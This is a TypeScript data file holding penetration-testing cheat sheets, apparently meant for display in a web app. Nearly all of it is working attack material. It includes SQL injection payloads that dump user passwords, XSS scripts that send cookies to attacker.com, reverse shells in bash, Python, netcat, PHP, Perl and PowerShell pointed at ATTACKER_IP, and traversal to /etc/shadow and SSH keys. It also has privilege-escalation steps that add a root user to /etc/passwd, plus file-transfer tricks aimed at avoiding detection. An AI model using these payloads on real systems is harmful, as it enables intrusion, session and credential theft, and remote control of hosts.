export interface CheatSheet {
  category: string;
  icon: string;
  items: { title: string; content: string }[];
}

export const cheatSheets: CheatSheet[] = [
  {
    category: "SQL Injection Payloads",
    icon: "Database",
    items: [
      {
        title: "Authentication Bypass",
        content: `' OR '1'='1' --\n' OR '1'='1' /*\n' OR 1=1 --\nadmin' --\nadmin' #\n' OR 'x'='x\n') OR ('1'='1\n' OR ''='\n1' OR '1'='1\n' UNION SELECT 1,1,1 --`,
      },
      {
        title: "UNION-Based",
        content: `' ORDER BY 1--\n' ORDER BY 2--\n' ORDER BY 3--\n' UNION SELECT NULL,NULL,NULL--\n' UNION SELECT 1,2,3--\n' UNION SELECT username,password,NULL FROM users--\n' UNION SELECT table_name,NULL,NULL FROM information_schema.tables--\n' UNION SELECT column_name,NULL,NULL FROM information_schema.columns WHERE table_name='users'--`,
      },
      {
        title: "Error-Based",
        content: `' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--\n' AND extractvalue(1,concat(0x7e,(SELECT version())))--\n' AND updatexml(1,concat(0x7e,(SELECT user())),1)--`,
      },
      {
        title: "Time-Based Blind",
        content: `' OR SLEEP(5)--\n' OR IF(1=1, SLEEP(5), 0)--\n'; WAITFOR DELAY '0:0:5'--\n' OR pg_sleep(5)--\n' AND BENCHMARK(5000000,MD5('test'))--`,
      },
      {
        title: "WAF Bypass",
        content: `# Space bypass\n'/**/OR/**/1=1--\n'+OR+1=1--\n'%09OR%091=1--\n\n# Keyword bypass\n'UNION ALL SELECT\n'uNiOn SeLeCt\n'UN/**/ION SE/**/LECT\n\n# Quote bypass\nCHAR(39) -- single quote in MySQL\nCHR(39) -- single quote in Oracle/PostgreSQL`,
      },
    ],
  },
  {
    category: "XSS Payloads",
    icon: "FileText",
    items: [
      {
        title: "Basic XSS",
        content: `<script>alert('XSS')</script>\n<script>alert(document.cookie)</script>\n<img src=x onerror="alert('XSS')">\n<svg onload="alert('XSS')">\n<body onload="alert('XSS')">\n<input autofocus onfocus="alert('XSS')">\n<marquee onstart="alert('XSS')">\n<video src=x onerror="alert('XSS')">\n<details open ontoggle="alert('XSS')">`,
      },
      {
        title: "Cookie Stealing",
        content: `<script>\nnew Image().src="http://attacker.com/steal?c="+document.cookie;\n</script>\n\n<script>\nfetch('http://attacker.com/steal?c='+document.cookie);\n</script>\n\n<img src=x onerror="fetch('http://attacker.com/steal?c='+document.cookie)">`,
      },
      {
        title: "Filter Bypass",
        content: `# Case variation\n<ScRiPt>alert('XSS')</ScRiPt>\n\n# Without parentheses\n<script>alert\`XSS\`</script>\n\n# HTML encoding\n&#60;script&#62;alert('XSS')&#60;/script&#62;\n\n# Event handlers\n<img src=x onerror=alert(1)>\n<svg/onload=alert(1)>\n<body/onload=alert(1)>\n\n# JavaScript URI\n<a href="javascript:alert(1)">Click</a>\n\n# Data URI\n<object data="data:text/html,<script>alert(1)</script>">`,
      },
      {
        title: "DOM-Based XSS",
        content: `# Common sinks\ndocument.write()\ndocument.innerHTML\neval()\nsetTimeout()\nsetInterval()\nlocation.href\nlocation.hash\n\n# Payload via URL hash\nhttp://target.com/page#<img src=x onerror=alert(1)>\n\n# Payload via URL parameter\nhttp://target.com/page?name=<script>alert(1)</script>`,
      },
    ],
  },
  {
    category: "Command Injection",
    icon: "Terminal",
    items: [
      {
        title: "Command Separators",
        content: `; ls\n&& ls\n|| ls\n| ls\n\`ls\`\n$(ls)\n%0a ls\n%0d ls\n\\n ls`,
      },
      {
        title: "Reverse Shells",
        content: `# Bash\nbash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1\n\n# Python\npython -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKER_IP",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);import pty; pty.spawn("/bin/bash")'\n\n# Netcat\nnc -e /bin/sh ATTACKER_IP 4444\nnc -c /bin/sh ATTACKER_IP 4444\nrm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ATTACKER_IP 4444 >/tmp/f\n\n# PHP\nphp -r '$sock=fsockopen("ATTACKER_IP",4444);exec("/bin/sh -i <&3 >&3 2>&3");'\n\n# Perl\nperl -e 'use Socket;$i="ATTACKER_IP";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'\n\n# PowerShell\npowershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient("ATTACKER_IP",4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()`,
      },
      {
        title: "Shell Upgrade",
        content: `# Python PTY\npython3 -c 'import pty;pty.spawn("/bin/bash")'\n\n# Script\nscript /dev/null -c bash\n\n# STTY\n# Background shell: Ctrl+Z\nstty raw -echo; fg\nexport TERM=xterm\nstty rows 40 columns 160\n\n# Socat\nsocat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:ATTACKER_IP:4444`,
      },
    ],
  },
  {
    category: "LFI/Path Traversal",
    icon: "Folder",
    items: [
      {
        title: "Basic Traversal",
        content: `../../../etc/passwd\n....//....//....//etc/passwd\n..%2f..%2f..%2fetc%2fpasswd\n%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd\n..%252f..%252f..%252fetc%252fpasswd  (double encoding)\n..\\\\..\\\\..\\\\etc\\\\passwd  (Windows)`,
      },
      {
        title: "Interesting Linux Files",
        content: `/etc/passwd\n/etc/shadow\n/etc/hosts\n/etc/hostname\n/etc/network/interfaces\n/proc/version\n/proc/self/environ\n/proc/self/cmdline\n/proc/self/status\n/var/log/auth.log\n/var/log/apache2/access.log\n/var/log/apache2/error.log\n/var/log/nginx/access.log\n/home/USER/.ssh/id_rsa\n/home/USER/.ssh/authorized_keys\n/home/USER/.bash_history\n/root/.bash_history\n/var/www/html/wp-config.php\n/var/www/html/.env`,
      },
      {
        title: "PHP Wrappers",
        content: `# Base64 encode source code\nphp://filter/convert.base64-encode/resource=config.php\n\n# Execute PHP from POST data\nphp://input\nPOST DATA: <?php system('id'); ?>\n\n# Data URI\ndata://text/plain,<?php system('id'); ?>\ndata://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==\n\n# Expect (if available)\nexpect://id`,
      },
    ],
  },
  {
    category: "Nmap Quick Reference",
    icon: "Search",
    items: [
      {
        title: "Scan Types",
        content: `# Quick scan\nnmap -sV -sC target.com\n\n# Full port scan\nnmap -p- -T4 target.com\n\n# UDP scan\nnmap -sU --top-ports 100 target.com\n\n# Aggressive scan\nnmap -A -T4 target.com\n\n# Stealth scan\nnmap -sS -T2 target.com\n\n# Vulnerability scan\nnmap --script=vuln target.com\n\n# Specific scripts\nnmap --script=http-enum,http-headers target.com\n\n# Subnet scan\nnmap -sn 192.168.1.0/24\n\n# Service version\nnmap -sV --version-intensity 5 target.com`,
      },
      {
        title: "Useful NSE Scripts",
        content: `# HTTP\nnmap --script=http-enum target\nnmap --script=http-headers target\nnmap --script=http-methods target\nnmap --script=http-sql-injection target\nnmap --script=http-vuln-* target\n\n# SMB\nnmap --script=smb-enum-shares target\nnmap --script=smb-vuln-* target\n\n# SSL\nnmap --script=ssl-heartbleed target\nnmap --script=ssl-enum-ciphers target\n\n# DNS\nnmap --script=dns-brute target\nnmap --script=dns-zone-transfer target`,
      },
    ],
  },
  {
    category: "Privilege Escalation",
    icon: "Rocket",
    items: [
      {
        title: "Linux Enumeration",
        content: `# System info\nuname -a\ncat /etc/os-release\ncat /proc/version\n\n# Current user\nid\nwhoami\nsudo -l\n\n# SUID binaries\nfind / -perm -4000 -type f 2>/dev/null\n\n# World-writable files\nfind / -writable -type f 2>/dev/null\n\n# Cron jobs\ncrontab -l\nls -la /etc/cron*\ncat /etc/crontab\n\n# Running processes\nps aux\nps aux | grep root\n\n# Network\nnetstat -tulnp\nss -tulnp\n\n# Capabilities\ngetcap -r / 2>/dev/null\n\n# Kernel exploits\n# Check kernel version then search exploit-db`,
      },
      {
        title: "Common PrivEsc Vectors",
        content: `# SUID exploitation\n# Check GTFOBins for SUID binaries\n\n# Sudo misconfiguration\nsudo -l\n# If (ALL) NOPASSWD: /usr/bin/vim\nsudo vim -c '!sh'\n\n# Cron job exploitation\n# If writable script in cron\necho 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1' >> /path/to/cron/script.sh\n\n# Writable /etc/passwd\nopenssl passwd -1 -salt hacker password123\necho 'hacker:HASH:0:0::/root:/bin/bash' >> /etc/passwd\n\n# PATH hijacking\necho '/bin/bash' > /tmp/service\nchmod +x /tmp/service\nexport PATH=/tmp:$PATH\n\n# Docker breakout (if in docker group)\ndocker run -v /:/mnt --rm -it alpine chroot /mnt sh\n\n# Capabilities\n# If python has cap_setuid\npython3 -c 'import os; os.setuid(0); os.system("/bin/bash")'`,
      },
    ],
  },
  {
    category: "Useful One-Liners",
    icon: "Zap",
    items: [
      {
        title: "File Transfer",
        content: `# Python HTTP server\npython3 -m http.server 8000\n\n# Download with wget\nwget http://attacker:8000/file\n\n# Download with curl\ncurl http://attacker:8000/file -o file\n\n# Netcat file transfer\n# Receiver: nc -lvnp 4444 > file\n# Sender: nc attacker 4444 < file\n\n# Base64 encoding (avoid detection)\n# Encode: base64 file > encoded.txt\n# Decode: base64 -d encoded.txt > file\n\n# PowerShell download\npowershell -c "(New-Object Net.WebClient).DownloadFile('http://attacker/file','C:\\temp\\file')"\npowershell -c "Invoke-WebRequest http://attacker/file -OutFile C:\\temp\\file"`,
      },
      {
        title: "Useful Commands",
        content: `# Find files\nfind / -name "*.txt" 2>/dev/null\nfind / -name "*.conf" 2>/dev/null\nfind / -name "*.db" 2>/dev/null\nfind / -user root -writable 2>/dev/null\n\n# Search file contents\ngrep -r "password" /var/www/ 2>/dev/null\ngrep -r "admin" /etc/ 2>/dev/null\ngrep -r "DB_PASSWORD" /var/www/ 2>/dev/null\n\n# Hash cracking\n# MD5: hashcat -m 0 hash.txt wordlist.txt\n# SHA1: hashcat -m 100 hash.txt wordlist.txt\n# SHA256: hashcat -m 1400 hash.txt wordlist.txt\n# NTLM: hashcat -m 1000 hash.txt wordlist.txt\n# bcrypt: hashcat -m 3200 hash.txt wordlist.txt\n\n# Port forwarding with SSH\nssh -L 8080:internal:80 user@jumpbox\nssh -R 8080:localhost:80 user@attacker\nssh -D 9050 user@jumpbox  # SOCKS proxy`,
      },
    ],
  },
];
